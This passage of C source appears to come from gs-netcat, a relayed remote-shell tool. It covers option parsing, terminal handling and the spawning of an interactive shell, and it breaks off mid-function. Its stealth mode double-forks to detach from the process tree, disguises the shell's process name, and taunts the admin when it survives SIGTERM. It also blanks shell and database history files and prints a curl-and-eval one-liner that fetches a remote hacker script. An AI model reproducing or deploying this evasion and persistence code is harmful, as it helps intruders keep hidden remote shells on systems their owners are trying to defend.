	GS_CTX_setsockopt(&gopt.gs_ctx, GS_OPT_GS_HOST, gopt.gs_host, 0);
	GS_CTX_setsockopt(&gopt.gs_ctx, GS_OPT_GS_SHELL, gopt.gs_shell, 0);
	GS_CTX_setsockopt(&gopt.gs_ctx, GS_OPT_GS_DOMAIN, gopt.gs_domain, 0);
	GS_CTX_setsockopt(&gopt.gs_ctx, GS_OPT_GS_WORKDIR, gopt.gs_workdir, 0);

	// Prevent startup messages if gs-netcat is started as sub-system from
	// gs-sftp or gs-mount
	if (!(gopt.flags & GSC_FL_OPT_QUIET))
		gopt.is_greetings = 1;
	if (GS_GETENV2("NO_GREETINGS") != NULL)
		gopt.is_greetings = 0;

	char *gs_args = GS_GETENV2("ARGS");

	int is_sec_by_prompt = 0;
	if ((gopt.sec_file == NULL) && (gopt.sec_str == NULL))
		is_sec_by_prompt = 1;

	if (gopt.flags & GSC_FL_IS_STEALTH) {
		// No "=Secret   :" if GS_ARGS is set as we assume secret is passed
		// by GS_ARGS (and thus known to user)
		if (gs_args != NULL)
			gopt.is_greetings = 0;
		
		// do not allow execution without supplied secret.
		if ((gs_args == NULL) && (is_sec_by_prompt)) {
			system("uname -a");
			exit(1);
		}
	}

	if (gs_args != NULL)
		GS_LOG_V("=Extra arguments: '%s'\n", gs_args);

	// Clear the env. This is no longer needed. SWD will set these again on re-exec.
	zap_env("_GS_SWD");
	zap_env("GS_ARGS");
	zap_env("GS_PROC_HIDDENNAME");
	zap_env("GS_NAME");
	zap_env("GS_BEACON");
	zap_env("GS_PORT");
	zap_env("GS_HOST");
	zap_env("_GS_SYSTEMD_RUN");
	zap_env("_GS_FS_EXENAME");
	zap_env("_GS_REEXEC_DONE");

	if ((gopt.flags & GSC_FL_OPT_QUIET) && (!is_sec_by_prompt))
		gopt.is_greetings = 0;

	gopt.sec_str = GS_user_secret(&gopt.gs_ctx, gopt.sec_file, gopt.sec_str);
	if (gopt.sec_str == NULL)
		ERREXIT("%s\n", GS_CTX_strerror(&gopt.gs_ctx));

	if (gopt.is_greetings) { //&& (!(gopt.flags & GSC_FL_OPT_G))) {
		FILE *tmp = gopt.log_fp;
		if (gopt.log_fp == NULL)
			gopt.log_fp = gopt.err_fp;
		GS_LOG("=Secret         : %s\n", gopt.sec_str);
		gopt.log_fp = tmp;
	}

	if ((gopt.is_greetings) && (gopt.gs_id_str))
		GS_LOG("=ID             : %s\n", gopt.gs_id_str);

	/* Convert a secret string to an address */
	GS_ADDR_sec2addr(&gopt.gs_addr, gopt.sec_str, gopt.gs_id_str);

	GS_LOG_V("=GS Address     : %s\n", GS_addr2hex(NULL, gopt.gs_addr.addr));

	gopt.is_stdin_a_tty = isatty(STDIN_FILENO);
	// Interactive session but not a TTY: Assume user is piping commands into the shell.
	if ((gopt.is_interactive && !(gopt.flags & GSC_FL_IS_SERVER) && !gopt.is_stdin_a_tty))
		gopt.is_stdin_ignore_eof = 1;

}

void
usage(const char *params)
{
	if (!(gopt.flags & GSC_FL_IS_STEALTH))
		fprintf(stderr, "Version %s%s, %s %s [%s]\n", PACKAGE_VERSION, gopt.is_built_debug?"#debug":"", __DATE__, __TIME__, OPENSSL_VERSION_TEXT);

#ifndef STEALTH
	while (*params)
	{
		switch (params[0])
		{
			case 'L':
				fprintf(stderr, "  -L <file>    Logfile\n");
				break;
			case 'q':
				fprintf(stderr, "  -q           Quiet. No log output\n");
				break;
			case 'v':
				fprintf(stderr, "  -v           Verbose. -vv more verbose. -vvv insanely verbose\n");
				break;
			case 'r':
				fprintf(stderr, "  -r           Receive-only. Terminate when no more data.\n");
				break;
			case 'I':
				fprintf(stderr, "  -I           Ignore EOF on stdin.\n");
				break;
			case 's':
				fprintf(stderr, "  -s <secret>  Secret (e.g. password).\n");
				break;
			case 'k':
				fprintf(stderr, "  -k <file>    Read Secret from file.\n");
				break;
			case 'l':
				fprintf(stderr, "  -l           Listening server [default: client]\n");
				break;
			case 'g':
				fprintf(stderr, "  -g           Generate a Secret (random)\n");
				break;
			case 'a':
				fprintf(stderr, "  -a <token>   Set listen password\n");
				break;
			case 'w':
				fprintf(stderr, "  -w           Wait for server to become available [client only]\n");
				break;
			case 'A':
				fprintf(stderr, "  -A           Be server if no server is listening\n");
				break;
			case 'C':
				fprintf(stderr, "  -C           Disable encryption\n");
				break;
			case 'T':
				fprintf(stderr, "  -T           Use TOR or any Socks proxy (See gs-netcat(1))\n");
				break;
		}

		params++;
	}
#endif // !STEALTH
}

static void
zap_arg(char *str)
{
	int len;

	len = strlen(str);
	memset(str, '*', len);
}

char *
getcwdx(void)
{
#if defined(__sun) && defined(HAVE_OPEN64)
	// This is solaris 10
	return getcwd(NULL, GS_PATH_MAX + 1); // solaris10 segfaults if size is 0...
#else
	return getcwd(NULL, 0);
#endif
}

void
open_logfile(const char *fn) {
	if (gopt.is_logfile)
		return;
	gopt.is_logfile = 1;
	gopt.log_fp = fopen(fn, "a");
	if (gopt.log_fp == NULL)
		ERREXIT("fopen(%s): %s\n", fn, strerror(errno));
	
	int fd = fileno(gopt.log_fp);
	fcntl(fd, F_SETFD, fcntl(fd, F_GETFD) | FD_CLOEXEC);
	gopt.err_fp = gopt.log_fp;
}

void
do_getopt(int argc, char *argv[])
{
	int c;

	opterr = 0;
	while ((c = getopt(argc, argv, UTILS_GETOPT_STR)) != -1)
	{
		switch (c)
		{
			case 'v':
				gopt.verbosity += 1;
				gopt.flags &= ~GSC_FL_OPT_QUIET;
				break;
			case 'L':
				if (GS_GETENV2("LOGFILE") == NULL)
					open_logfile(optarg);
				break;
			case 'T':
				gopt.flags |= GSC_FL_OPT_TOR;
				break;
			case 'q':
				if (gopt.verbosity <= 0)
					gopt.flags |= GSC_FL_OPT_QUIET;
				break;
			case 'r':
				gopt.is_receive_only = 1;
				break;
			case 'I':
				gopt.is_stdin_ignore_eof = 1;
				break;
			case 'i':
				gopt.is_interactive = 1;
				break;
			case 'C':
				gopt.is_no_encryption = 1;
				break;
			case 'A':
				gopt.is_client_or_server = 1;
				break;
			case 'w':
				gopt.flags |= GSC_FL_OPT_WAITFOR_SERVER;
				break;
			case 'a':
				/* This only becomes secure when the initial GS-network connection is done by TLS
				 * (at least for the listening server to submit the token securely to the server so that
				 * the server rejects any listening attempt that uses a bad token)
				 */
				GS_LOG("*** WARNING *** -a not fully supported yet. Trying our best...\n");
				gopt.token_str = optarg;
				break;
			case 'l':
				gopt.flags |= GSC_FL_IS_SERVER;
				break;
			case 's':
				gopt.flags |= GSC_FL_OPT_SEC;
				gopt.sec_str = strdup(optarg);
				zap_arg(optarg);
				break;
			case 'k':
				gopt.sec_file = strdup(optarg);
				zap_arg(optarg);
				break;
			case 'N':
				if (*optarg == '\0') {
					// Will be set later if still NULL but GSC_FL_USEHOSTID is set
					gopt.flags |= GSC_FL_USEHOSTID;
					break;
				}
				gopt.gs_id_str = strdup(optarg);
				break;
			case 'g':		/* Generate a secret */
				gopt.flags |= GSC_FL_OPT_G;
				break;
#ifndef STEALTH
			case '3':
				if (strcmp(optarg, "1337") == 0)
					GS_LOG("!!Greets to 0xD1G, xaitax and the rest of https://t.me/thcorg!!\n");
#endif
		}
	}
}

static struct termios tios_saved;
static int is_stty_raw;
static int is_stty_nopty;
/*
 * Client only: Save TTY state and set raw mode.
 */
void
stty_set_raw(void)
{
	int ret;

	if (is_stty_raw != 0)
		return;

	if (!isatty(STDIN_FILENO))
		return;

    struct termios tios;
    ret = tcgetattr(STDIN_FILENO, &tios);
    if (ret != 0)
    	return;
    memcpy(&tios_saved, &tios, sizeof tios_saved);
    // -----BEGIN ORIG-----
	// tios.c_iflag &= ~(BRKINT | ICRNL | INPCK | ISTRIP | IXON);
	// tios.c_oflag &= ~(OPOST);
	// tios.c_lflag &= ~(ECHO | ICANON | IEXTEN | ISIG);
	// tios.c_cflag |= (CS8);
	// -----BEGIN NEW-----
    // tios.c_iflag &= ~(IGNBRK | BRKINT | PARMRK | ISTRIP | INLCR | IGNCR | ICRNL | IXON | IXANY | IXOFF);
	// tios.c_oflag &= ~(OPOST);
	// tios.c_lflag &= ~(ECHO | ECHONL | ICANON | ISIG | IEXTEN);
	// tios.c_cflag &= ~(CSIZE | PARENB);	// stty -a shows rows/columns correctly
	// tios.c_cflag |= (CS8);
	// -----BEGIN SSH-----
    tios.c_iflag |= IGNPAR;
    tios.c_iflag &= ~(ISTRIP | INLCR | IGNCR | ICRNL | IXON | IXANY | IXOFF);
#ifdef IUCLC
    tios.c_iflag &= ~IUCLC;
#endif
    tios.c_lflag &= ~(ISIG | ICANON | ECHO | ECHOE | ECHOK | ECHONL);
#ifdef IEXTEN
    tios.c_lflag &= ~IEXTEN;
#endif
    tios.c_oflag &= ~OPOST;
    tios.c_cc[VMIN] = 1;
    tios.c_cc[VTIME] = 0;
    tcsetattr(STDIN_FILENO, TCSADRAIN, &tios);
    // tcsetattr(STDIN_FILENO, TCSAFLUSH, &tios);
    
    /* Set NON blocking */
    // fcntl(STDIN_FILENO, F_SETFL, O_NONBLOCK | fcntl(STDIN_FILENO, F_GETFL, 0));

    is_stty_raw = 1;
}

// Switch from RAW to NO-PTY
// Called when server could not allocated PTY and goes into 
// dump terminal mode.
void
stty_switch_nopty(void)
{
	if (is_stty_nopty != 0)
		return;

	if (is_stty_raw == 0)
		DEBUGF_R("ERROR: switch_nopty() while stty is not raw\n");

	if (!isatty(STDIN_FILENO))
		return;

	// Use print as this must always go out to stdin (never log file) as the \r\n
	// make the terminal look less messed up when bash reports bad ioctl.
	printf("\r=No PTY on remote. Using dump terminal instead.\r\n");
	int ret;
    struct termios tios;
    ret = tcgetattr(STDIN_FILENO, &tios);
    if (ret != 0)
    	return;
    tios.c_oflag |= OPOST;
    tcsetattr(STDIN_FILENO, TCSADRAIN, &tios);

    is_stty_nopty = 1;
}

/*
 * Restore TTY state
 */
void
stty_reset(void)
{
	if (is_stty_raw == 0)
		return;

	is_stty_raw = 0;
	is_stty_nopty = 0;
	DEBUGF_G("resetting TTY\n");
    tcsetattr(STDIN_FILENO, TCSADRAIN, &tios_saved);
}

static const char esc_seq[] = "\r~.\r";
static int esc_pos;
/*
 * In interactive mode/Client mode, check if User typed '\n~.\n' escape
 * sequence.
 */
void
stty_check_esc(GS *gs, char c)
{
	// DEBUGF_R("checking %d on esc_pos %d == %d\n", c, esc_pos, esc_seq[esc_pos]);
	if (c == esc_seq[esc_pos])
	{
		esc_pos++;
		if (esc_pos < sizeof esc_seq - 1)
			return;

		DEBUGF_M("ESC detected. EXITING...\n");
		/* Hard exit */
		stty_reset();
		exit(0);
		return;
	}
	esc_pos = 0;
	if (c == esc_seq[0])
		esc_pos = 1;
}

// Try our best to send a SIGINT to the foreground process of the
// specified pid (bash).
// This is used when no PTY is available and the client sends a CTRL-C.
// Hack: Just send it to the last child that the pid spawned. This
// may be a background process (sleep 31337 &). Ideally we should check
// if the last process is a foreground process.
void
ctrl_c_child(pid_t pid)
{
	char buf[1024];
	char *ptr;
	char *end;
	FILE *fp;

	DEBUGF_Y("Ctrl-c child(%d)'s children\n", pid);
	snprintf(buf, sizeof buf, "/proc/%d/task/%d/children", pid, pid);
	fp = fopen(buf, "r");
	if (fp == NULL)
	{
		DEBUGF_M("fopen(%s) failed\n", buf);
		return;
	}
	ptr = fgets(buf, sizeof buf, fp);
	fclose(fp);

	if (ptr != NULL)
	{
		end = ptr + strlen(ptr);
		while (ptr < end)
		{
			end--;
			if (*end != ' ')
				break;
			*end = 0;
		}
	}

	if ((ptr == NULL) || (ptr >= end))
	{
		// SIGINT to bash to clear command line
		kill(pid, SIGINT);
		return;
	}

	// Get last PID in file and hope that's the foreground process
	ptr = strrchr(buf, ' ');
	if (ptr == NULL)
		ptr = buf;  // Only 1 PID in there

	int child = atoi(ptr);
	if (child <= 0)
	{
		DEBUGF_R("children entry not valid: %s\n", ptr);
		return;
	}

	// Send to process entire process group
	pid_t pgrp = getpgid(child);
	kill(-pgrp, SIGINT);
}


/*
 * Return SHELL_PATH, shell name (/bin/bash , -bash) and prgname (procps)
 */
static const char *
mk_shellname(const char *shell, char *shell_name, ssize_t len, const char **prgname)
{
	char *dfl_shell = NULL;
	const char *ptr;
	struct stat sb;
	if (stat("/bin/bash", &sb) == 0) {
		dfl_shell = "/bin/bash";
	} else if (stat("/usr/bin/bash", &sb) == 0) {
		dfl_shell = "/usr/bin/bash";
	} else if (stat("/usr/local/bin/bash", &sb) == 0) {
		dfl_shell = "/usr/local/bin/bash";
	} else if (stat("/bin/csh", &sb) == 0) {
		dfl_shell = "/bin/csh";
	} else if (stat("/bin/sh", &sb) == 0) {
		dfl_shell = "/bin/sh";
	} else if (stat("./bash", &sb) == 0) {
		dfl_shell = "./bash";
	} else if (stat("./sh", &sb) == 0) {
		dfl_shell = "./sh";
	} else if (stat("/cygdrive/c/WINDOWS/system32/cmd.exe", &sb) == 0)
		dfl_shell = "/cygdrive/c/WINDOWS/system32/cmd.exe";

	if ((shell != NULL) && (shell[0] == '\0'))
		shell = NULL;
		
	// Check if absolute 'shell' exists or name exists in /bin, /usr/bin
	while (shell != NULL)
	{
		ptr = strrchr(shell, '/');
		if (ptr != NULL)
		{
			// /bin/sh, /bin/bash, ./sh, ./bash
			if (stat(shell, &sb) != 0)
				shell = NULL; // SHELL= was set to absolute path but file does not exist
			break;
		}
		// HERE: SHELL= was not an absolute path.

		char buf[32];
		snprintf(buf, sizeof buf, "/bin/%s", shell);
		if (stat(buf, &sb) == 0) {
			shell = strdup(buf);
			break;
		}
		snprintf(buf, sizeof buf, "/usr/bin/%s", shell);
		if (stat(buf, &sb) == 0) {
			shell = strdup(buf);
			break;
		}
		snprintf(buf, sizeof buf, "/usr/local/bin/%s", shell);
		if (stat(buf, &sb) == 0) {
			shell = strdup(buf);
			break;
		}

		shell = NULL;
	}

	// HERE: shell is an absolute path or NULL

	// Check that it's a known shell (bash, fish, zsh, sh, csh, tcsh)
	// but favour bash if exists (is_great_shell == 1).
	// If no default_shell exists on this system then go with what user
	// provided (could be /bin/false :/).
	while (shell != NULL) {
		ptr = strrchr(shell, '/');
		if (ptr == NULL)
			break; // CAN NOT HAPPEN.
		ptr++;

		size_t sz = strlen(ptr);
		// Check for known-good shell
		if (sz == 4) {
			if (strcmp(ptr, "bash") == 0)
				break;
			if (strcmp(ptr, "fish") == 0)
				break;
			if (strcmp(ptr, "tcsh") == 0)
				break;
		} else if (sz == 3) {
			if (strcmp(ptr, "zsh") == 0)
				break;
			if (strcmp(ptr, "csh") == 0)
				break;
		}

		// Not a known-good shell.
		// Use default shell (if available). Otherwise shell remains whatever used supplied via SHELL=.
		if (dfl_shell != NULL)
			shell = dfl_shell;
		break;
	}

	if (shell == NULL)
		shell = dfl_shell;

	// BAIL if no shell found at all, not /bin/sh and not even user supplied SHELL=.
	if (shell == NULL)
		return NULL;

	ptr = strrchr(shell, '/');
	if (ptr != NULL)
		ptr++;
	else
		ptr = shell; // CAN NOT HAPPEN.

	*prgname = NULL;

	if (gopt.flags & GSC_FL_IS_STEALTH) {
		struct stat st;
		// Set PRGNAME unless it's a link (BusyBox etc), which relies on the original argv0
		if (lstat(shell, &st) == 0) {
			if (!S_ISLNK(st.st_mode))
				*prgname = gopt.proc_hiddenname?:GSNC_PROC_HN_SIGTERM; // HIDE as prg_name
		}
	}
	
	snprintf(shell_name, len, "-%s", ptr);
	if (*prgname == NULL)
		*prgname = shell_name;

	return shell;
}

static void
setup_cmd_child(int except_fd)
{
	/* Close all (but 1 end of socketpair) fd's */
	int i;
	int max = MIN(getdtablesize(), FD_SETSIZE);
	for (i = 3; i < max; i++)
	{
		if (i == except_fd)
			continue;
		close(i);
	}

	signal(SIGCHLD, SIG_DFL);
	signal(SIGPIPE, SIG_DFL);
}

#ifndef HAVE_OPENPTY
static int
openpty(int *amaster, int *aslave, void *a, void *b, void *c)
{
	int master;
	int slave;

	master = posix_openpt(O_RDWR | O_NOCTTY);
	if (master == -1)
		return -1;

	if (grantpt(master) != 0)
		return -1;
	if (unlockpt(master) != 0)
		return -1;

	slave = open(ptsname(master), O_RDWR | O_NOCTTY);
	if (slave < 0)
		return -1;

# if defined __sun || defined __hpux /* Solaris, HP-UX */
  if (ioctl (slave, I_PUSH, "ptem") < 0
      || ioctl (slave, I_PUSH, "ldterm") < 0
#  if defined __sun
      || ioctl (slave, I_PUSH, "ttcompat") < 0
#  endif
     )
    {
      close (slave);
      return -1;
    }
# endif	

    *amaster = master;
    *aslave = slave;

    return 0;
}
#endif	/* HAVE_OPENPTY */

void
tty_leader(int fd) {
	setsid();
#ifdef TIOCSCTTY
	// Become the controlling terminal
	if (ioctl(fd, TIOCSCTTY, NULL) == 0)
		return;
#endif
	// Try any other way to become controlling terminal
	char *ptr = ttyname(fd);
	if (ptr == NULL)
		return;
	int newfd;
	newfd = open(ptr, O_RDWR); // Becoming a controlling terminal
    close(newfd);
}

// Make the PPID equal to 1 (unlink from process tree) in STEALTH mode
static pid_t
try_doublefork(void) {
	int fds[2];
	pid_t pid;

	if (gopt.flags & GSC_FL_IS_STEALTH)
		pipe(fds); //, O_CLOEXEC | O_DIRECT);
	
	pid = fork();
	if (pid < 0)
		return pid;
	
	if (pid > 0) {
		// PARENT
		if (!(gopt.flags & GSC_FL_IS_STEALTH))
			return pid; // NO double fork needed. Return the pid of the child.

		// HERE: Doublefork
		// Wait for the pid of the grandchild.
		if (read(fds[0], &pid, sizeof pid) != sizeof pid)
			pid = -1; // grandchild's pid is unknown.
		close(fds[0]);
		close(fds[1]);
		return pid;
	}

	// CHILD
	if (!(gopt.flags & GSC_FL_IS_STEALTH))
		return 0; // NO double fork needed.

	pid = fork();
	if (pid <= 0) {
		// GRANDCHILD _or_ ERROR
		close(fds[0]);
		close(fds[1]);
		return 0;
	}

	write(fds[1], &pid, sizeof pid);
	_exit(0);
	return -1; // NOT REACHED.
}

// Must use my own forkpty() because OpenBSD and FreeBSD <10.x do not
// allow to re-assign controlling terminals that were already assigned
// previously - a feature that's needed for GS_STEALTH to force parent-pid
// to become 1.
static int
myforkpty(int *fd, void *a, void *b, void *c)
{
	pid_t pid;
	int slave;
	int master;

	if (openpty(&master, &slave, NULL, NULL, NULL) == -1)
		return -1;

	pid = try_doublefork();
	if (pid < 0)
		return -2;

	if (pid > 0) {
		// PARENT
		close(slave);
		*fd = master;
		return pid;
	}

	/* CHILD */
	close(master);

#ifdef TIOCNOTTY
	// Give up this controlling terminal if we are already controlling
	ioctl(slave, TIOCNOTTY, NULL);
#endif
	tty_leader(slave);
	dup2(slave, 0);
	dup2(slave, 1);
	dup2(slave, 2);
	if (slave > 2)
		close(slave);

	return 0;	// CHILD
}

static pid_t
forkfd(int *fd)
{
	int fds[2];
	int ret;
	pid_t pid;

	ret = socketpair(AF_UNIX, SOCK_STREAM, 0, fds);
	if (ret != 0)
		return -1;

	pid = try_doublefork();
	if (pid < 0)
		return pid;

	if (pid > 0) {
		/* HERE: Parent process */
		close(fds[0]);
		*fd = fds[1];

		return pid;
	}

	// CHILD
	close(fds[1]);

	// Put this child into its own group.
	// Otherwise keypress 'Ctrl-C' on the server would not
	// send SIGINT to the server but to the forked child() (bash).
	setsid();

	dup2(fds[0], STDOUT_FILENO);
	dup2(fds[0], STDERR_FILENO);
	dup2(fds[0], STDIN_FILENO);
	*fd = fds[0];

	return pid;
}

// Child's process stderr goes to client via TCP. On (some) Cygwin/Windows
// we need to sleep() for the stderr buffer to flush (wtf).
#define SLOWEXIT(a...)	do { \
	fprintf(stderr, "ERROR: "); \
	fprintf(stderr, a); \
	sleep(1); \
	exit(255); \
} while (0)

static int
pty_cmd(GS_CTX *ctx, const char *cmd, pid_t *pidptr, int *err)
{
	pid_t pid;
	int fd = -1;
	int is_nopty = 0;
	pid_t gsnc_pid = getpid();

	*err = 0;
	pid = myforkpty(&fd, NULL, NULL, NULL);
	if (pid < 0) {
		*err = GS_FD_CMD_ERR_NOPTY;
		is_nopty = 1;
		// In restricted environments /dev/ptmx is not available.
		// Drop into a dump shell (without PTY control) and
		// emulate Ctrl-C etc. There will be dragons...
		pid = forkfd(&fd);
		if (pid < 0)
			return -1;
	}
	XASSERT(pid >= 0, "Error: forkpty()=%d: %s\n", pid, strerror(errno));

	if (pid > 0) {
		/* HERE: Parent */

		// *pidptr is used to emulate CTRL-c when TTY allocation fails and
		// for filetransfer to get the CWD of the shell.
		DEBUGF_R("PID is now %d [fd=%d]\n", pid, fd);

		if (pidptr)
			*pidptr = pid;

		return fd; // TTY master
	}

	/* HERE: Child */
	setup_cmd_child(fd /* -1, ignore */);

	signal(SIGINT, SIG_DFL);
	signal(SIGCHLD, SIG_DFL);
	signal(SIGTERM, SIG_DFL);

	char **envp;
	size_t envplen = 0;
	envp = calloc(64, sizeof *envp);

	/* Find out default ENV (just in case they do not exist in current
	 * env-variable such as when started during bootup.
	 * Note: Do not use shell from /etc/passwd as this might be /bin/nologin.
	 * Instead, use the same shell that was used when gs-netcat server got
	 * started.
	 */
	const char *shell = NULL; //"/bin/sh"; // default
	char shell_name[64];	// e.g. -bash
	const char *prg_name;
	shell_name[0] = '\0';
	if (cmd == NULL)
		shell = ctx->gs_shell?:GS_getenv("SHELL");
	shell = mk_shellname(shell, shell_name, sizeof shell_name, &prg_name);
	if (shell == NULL)
		SLOWEXIT("No shell found in /bin or /usr/bin or ./. Try setting SHELL=\n");

	char buf[1024];
	snprintf(buf, sizeof buf, "SHELL=%s", shell);
	envp[envplen++] = strdup(buf);

	char *user = "root";
	char *home_env = "HOME=/root";
	char *home_workdir = ctx->gs_workdir?:GS_GETENV2("WORKDIR"); // GS_WORKDIR is set
	struct passwd *pwd;
	pwd = getpwuid(getuid());
	if (pwd != NULL) {
		user = strdup(pwd->pw_name);
		snprintf(buf, sizeof buf, "HOME=%s", pwd->pw_dir);
		home_env = strdup(buf);
	}
	envp[envplen++] = home_env;
	// if HOME= is not set then assume we were started from systemd
	// and like to change WorkDir to user's ~/ (unelss GS_WORKDIR= is set)
	if (home_workdir == NULL) {
		if ((GS_getenv("HOME") == NULL) && (pwd != NULL))
			home_workdir = pwd->pw_dir;
	}
	if (home_workdir != NULL)
		chdir(home_workdir);

	// Sometimes the user has no home directory or there is no .bashrc.
	// Do the best we can to set a nice prompt and give a hint to the user.
	char *str = "\\[\\033[36m\\]\\u\\[\\033[m\\]@\\[\\033[32m\\]\\h:\\[\\033[33;1m\\]\\w\\[\\033[m\\]\\$ ";
	snprintf(buf, sizeof buf, "PS1=%s", str);
	printf("\
=Tip            : Press "CDM"Ctrl-e c"CN" for elite console\n\
=Tip            : "CDC"PS1='%s'"CN"\n\
", str);
	if (gopt.flags & GSC_FL_IS_STEALTH) {
		printf("\
=Tip            : "CDC"eval \"$(curl -SsfL https://github.com/hackerschoice/hackshell/raw/main/hackshell.sh)\""CN"\n");
	}
	if (GS_getenv("PS1") == NULL) {
		// Note: This only works for /bin/sh because some bash reset this value.
		envp[envplen++] = strdup(buf);
		envp[envplen++] = "PS2=> ";
	}

	// set GS_TOKEN, which the shell may use for all kind of jobs.
	// It is linked to the GS_SECRET (and only changes if GS_SECRET changes).
	unsigned char mdres[SHA256_DIGEST_LENGTH];
	EVP_MD_CTX *mdctx = EVP_MD_CTX_create();
	EVP_DigestInit_ex(mdctx, EVP_sha256(), NULL);
	EVP_DigestUpdate(mdctx, gopt.sec_str, strlen(gopt.sec_str));
	EVP_DigestFinal_ex(mdctx, mdres, NULL);
	EVP_MD_CTX_destroy(mdctx);
	char res[GS_SECRET_MAX_LEN * 2];
	size_t len = sizeof res;
	GS_bin2b58(res, &len, mdres, sizeof mdres);
	res[16] = 0;
	snprintf(buf, sizeof buf, "GS_TOKEN=%s", res);
	envp[envplen++] = strdup(buf);

	snprintf(buf, sizeof buf, "USER=%s", user);
	envp[envplen++] = strdup(buf);
	snprintf(buf, sizeof buf, "LOGNAME=%s", user);
	envp[envplen++] = strdup(buf);

	char *ptr;
	if (shell[0] == '.') {
		// Windows without cygwin install executes ./bash or ./sh
		snprintf(buf, sizeof buf, "PATH=%s:%s", getcwdx()?:"/", "/usr/bin:/bin:/usr/sbin:/sbin");
	} else {
		// "/usr/bin:/bin:/usr/sbin:/sbin"
		// Start with a clean PATH (like OpenSSH does).
		struct stat sb;
		str=DEFAULT_PATH;
		if (stat("/data/data/com.termux/files/usr/bin", &sb) == 0)
			str=ANDROID_PATH":"DEFAULT_PATH;
		snprintf(buf, sizeof buf, "PATH=%s", str);
	}
	envp[envplen++] = strdup(buf);

	snprintf(buf, sizeof buf, "MAIL=/var/mail/%.50s", user);
	envp[envplen++] = strdup(buf);

	// STY = Confuses screen if gs-netcat is started from within screen (OSX)
	// GSOCKET_ARGS = Otherwise any further gs-netcat command would
	//    execute with same (hidden) commands as the current shell.
	// HISTFILE= does not work on oh-my-zsh (it sets it again)
	// FIXME: See OpenSSH/session.c:
	// 1. Read /etc/default/login
	// 2. Retrieve TZ, TERM, DISPLAY, LANG, LC from client.
	// 3. Add ~/.ssh/environment
	envp[envplen++] = "TERM=xterm-256color";
	envp[envplen++] = "HISTFILE=/dev/null";
	envp[envplen++] = "LESSHISTFILE=-";
	envp[envplen++] = "REDISCLI_HISTFILE=/dev/null";
	envp[envplen++] = "MYSQL_HISTFILE=/dev/null";
	envp[envplen++] = "T=\t~$:?";
	// Cant use C.UTF-8 here because it screws up `systemctl status` output
	envp[envplen++] = "LANG=en_US.UTF-8";
	envp[envplen++] = "GS_CONFIG_READ=0";
	envp[envplen++] = "LC_PTY=1"; // disable pty sniffer
	snprintf(buf, sizeof buf, "GSNC_PID=%d", gsnc_pid);
	envp[envplen++] =  strdup(buf);

	// If server had HOST/PORT in ENV or config then pass these to the user's shell:
	// Subsequent 'gsnc -s ...' shall go to the same gs-relay.
	if (gopt.gs_host) {
		snprintf(buf, sizeof buf, "GS_HOST=%s", gopt.gs_host);
		envp[envplen++] = strdup(buf);
	}
	if (gopt.gs_port > 0) {
		snprintf(buf, sizeof buf, "GS_PORT=%d", gopt.gs_port);
		envp[envplen++] = strdup(buf);
	}

	if (gopt.flags & GSC_FL_IS_STEALTH) {
		if (gopt.flags & GSC_FL_SWD_SURVIVED_SIGTERM)
			printf("="CDR"WARNING"CN"        : Admin tried to SIGTERM us. Now hidden as '"CDY GSNC_PROC_HN_SIGTERM CN"'\n");
	}

	ptr = gopt.prg_exename;
	if (ptr == NULL) {
		printf("="CDR"WARNING"CN"        : GSNC is not installed permanently (will not survive a reboot)\n");
	} else {
		struct stat sb;
		if (stat(ptr, &sb) != 0) {
			printf("="CDR"WARNING"CN"        : GSNC has been removed: "CDY"%s"CN"\n", ptr);
			ptr = NULL;
		}
	}

	if (ptr == NULL) {
		char procpidexe[64];
		snprintf(procpidexe, sizeof procpidexe, "/proc/%d/exe", gsnc_pid);
		if ((fd = open(procpidexe, O_RDONLY)) >= 0) {
			close(fd);
			ptr = procpidexe;
		}
	}

	if (ptr != NULL) {
		snprintf(buf, sizeof buf, "GSNC=%s", ptr);
		envp[envplen++] = strdup(buf);
	}

	if (cmd != NULL) {
		execle("/bin/sh", cmd, "-c", cmd, NULL, envp);
		SLOWEXIT("exec(%s) failed: %s\n", cmd, strerror(errno));
	} 
	fflush(stdout);

	if (is_nopty) {
		const char *args = "-il";	// bash, fish, zsh
		if (strcmp(shell_name, "-sh") == 0)
			args = "-i";	// solaris 10 /bin/sh does not like -l
		if (strcmp(shell_name, "-csh") == 0)
			execle(shell, prg_name, NULL, envp); // csh (fbsd) without any arguments
		execle(shell, prg_name, args, NULL, envp); // No PTY. Need '-il'.
	} else {
		// For PTY Terminals the -il is not needed
		execle(shell, prg_name, NULL, envp);
		fprintf(stderr, "ERROR: execle(%s) failed: %s\n", shell, strerror(errno));
		execlp("/bin/sh", "-sh", NULL);
		fprintf(stderr, "ERROR: execle(/bin/sh) failed: %s\n", strerror(errno));
	}

	fprintf(stderr, "Type 'Ctrl-e c' to start Elite Console.\n");
	while (1)
		sleep(100);

	exit(255); // NOT REACHED
	return -1; // NOT REACHED
}

/*
 * Spawn a cmd and return fd.
 */
int
fd_cmd(GS_CTX *ctx, const char *cmd, pid_t *pidptr, int *err)
{
	pid_t pid;
	int fds[2];
	int ret;

	*err = 0;

	if (gopt.is_interactive)
		return pty_cmd(ctx, cmd, pidptr, err);

	ret = socketpair(AF_UNIX, SOCK_STREAM, 0, fds);
	if (ret != 0)
		ERREXIT("pipe(): %s\n", strerror(errno));	/* FATAL */

	pid = fork();
	if (pid < 0)
		ERREXIT("fork(): %s\n", strerror(errno));	/* FATAL */

	if (pid == 0)
	{
		/* HERE: Child process */
		setup_cmd_child(fds[0]);
		dup2(fds[0], STDOUT_FILENO);
		dup2(fds[0], STDERR_FILENO);
		dup2(fds[0], STDIN_FILENO);
#ifdef __CYGWIN__
		// Cygwin throws "Connection reset by peer" on socketpair when system
		// is under heavy load if we execl() immediately.
		// It appears that perhaps the child executes to quickly. Any pending data
		// on stdout is then lost and the parent gets a read-error on the
		// socketpair-fd (Connection reset by peer). The only work around
		// is to add a 'sleep 0.2' to any executed command. Happens very
		// rarely. It can easily be reproduced by running test 7.1 with these
		// two lines:
		// write(fds[0], "Hello World\n", 12);
		// exit(0);
#endif

		execl("/bin/sh", cmd, "-c", cmd, NULL);
		ERREXIT("exec(%s) failed: %s\n", cmd, strerror(errno));
	}

	/* HERE: Parent process */
	if (pidptr)
		*pidptr = pid;
	close(fds[0]);

	return fds[1];
}

/*
 * Complete the connect() call
 * Return -1 on waiting.
 * Return -2 on fatal.
 */
int
fd_net_connect(GS_SELECT_CTX *ctx, int fd, uint32_t ip, uint16_t port)
{
	struct sockaddr_in addr;
	int ret;

	memset(&addr, 0, sizeof addr);
	addr.sin_family = AF_INET;
	addr.sin_addr.s_addr = ip;
